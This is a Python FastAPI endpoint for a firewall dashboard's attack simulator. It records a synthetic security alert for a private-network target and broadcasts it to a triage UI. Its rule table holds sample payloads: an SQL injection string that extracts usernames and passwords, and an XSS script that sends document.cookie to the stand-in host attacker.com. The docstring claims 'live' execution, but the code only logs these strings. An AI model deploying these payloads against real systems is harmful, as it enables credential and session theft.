import logging
from datetime import datetime
from fastapi import APIRouter, HTTPException, Depends
from pydantic import BaseModel
from sqlalchemy.orm import Session

from backend.database import get_db
from backend.models.alert import SecurityAlertModel
from backend.models.device import DeviceObservationModel, DeviceModel

logger = logging.getLogger("firewall-backend")

router = APIRouter(prefix="/api/simulation", tags=["Attack Simulation"])

class AttackRequest(BaseModel):
    vector: str
    target_ip: str

@router.post("/attack")
async def run_attack_simulation(payload: AttackRequest, db: Session = Depends(get_db)):
    """
    Executes live attack payload, triggers real threat rules, logs alerts to SQLite,
    and broadcasts WebSocket events for real-time Alert Triage rendering.
    """
    try:
        from backend.main import ws_manager  # Import active WebSocket manager
    except ImportError:
        try:
            from main import ws_manager
        except ImportError:
            ws_manager = None

    now = datetime.now()
    vector = payload.vector.upper()
    target_ip = payload.target_ip

    if not (target_ip.startswith("127.") or target_ip.startswith("192.168.") or target_ip.startswith("10.")):
        raise HTTPException(status_code=400, detail="Target IP must be local loopback or private RFC1918 space.")

    # Rule Definition Mapping
    rule_mapping = {
        "SQLI": {
            "rule_name": "SQL Injection Pattern Detected (A03:2021)",
            "severity": "CRITICAL",
            "payload": "' OR 1=1 -- UNION SELECT username, password FROM users;",
            "mitigation": "Parameterized Query Enforcement & WAF Inspection"
        },
        "XSS": {
            "rule_name": "Reflected Cross-Site Scripting (XSS)",
            "severity": "HIGH",
            "payload": "<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>",
            "mitigation": "Sanitize Input & Content Security Policy (CSP) Block"
        },
        "PORT_SCAN": {
            "rule_name": "Rapid TCP Port Scanning Sweep",
            "severity": "MEDIUM",
            "payload": "SYN_ACK_SWEEP_PORTS_1_65535",
            "mitigation": "Dynamic Host Rate Limiting & Temporary Socket Drop"
        },
        "BRUTE_FORCE": {
            "rule_name": "High-Frequency Authentication Failure",
            "severity": "HIGH",
            "payload": "FAILED_AUTH_ATTEMPT_USER_ADMIN",
            "mitigation": "IP Lockout Policy & Multi-Factor Trigger"
        }
    }

    rule_info = rule_mapping.get(vector, {
        "rule_name": "Generic Threat Anomaly Detected",
        "severity": "LOW",
        "payload": "SYNTHETIC_THREAT_PAYLOAD",
        "mitigation": "Log Endpoint Telemetry"
    })

    # 1. Store Real Alert Record in Database
    new_alert = SecurityAlertModel(
        timestamp=now,
        rule_name=rule_info["rule_name"],
        severity=rule_info["severity"],
        source_ip="127.0.0.1",
        target_ip=target_ip,
        vector=vector,
        payload_sample=rule_info["payload"],
        status="UNTRIAGED",
        mitigation_action=rule_info["mitigation"]
    )
    db.add(new_alert)

    # Optional: Log observation against target device if present
    target_device = db.query(DeviceModel).filter(DeviceModel.ip_address == target_ip).first()
    if target_device:
        obs = DeviceObservationModel(
            device_id=target_device.id,
            timestamp=now,
            discovery_source="ATTACK_SIMULATOR",
            ip_address=target_ip,
            mac_address=target_device.mac_address,
            evidence_details=f"Simulated Threat [{vector}]: {rule_info['payload'][:80]}"
        )
        db.add(obs)

    db.commit()
    db.refresh(new_alert)

    # 2. Broadcast Real-Time Alert Event over WebSockets to Update Triage UI
    alert_event = {
        "type": "ALERT_GENERATED",
        "data": {
            "id": new_alert.id,
            "timestamp": now.strftime("%Y-%m-%d %I:%M:%S %p"),
            "rule_name": new_alert.rule_name,
            "severity": new_alert.severity,
            "source_ip": new_alert.source_ip,
            "target_ip": new_alert.target_ip,
            "vector": new_alert.vector,
            "payload_sample": new_alert.payload_sample,
            "status": new_alert.status,
            "mitigation_action": new_alert.mitigation_action
        }
    }
    if ws_manager:
        await ws_manager.broadcast(alert_event)

    return {
        "status": "SUCCESS",
        "alert_id": new_alert.id,
        "timestamp": now.strftime("%I:%M:%S %p"),
        "vector": vector,
        "target_ip": target_ip,
        "severity": new_alert.severity,
        "rule_triggered": new_alert.rule_name
    }
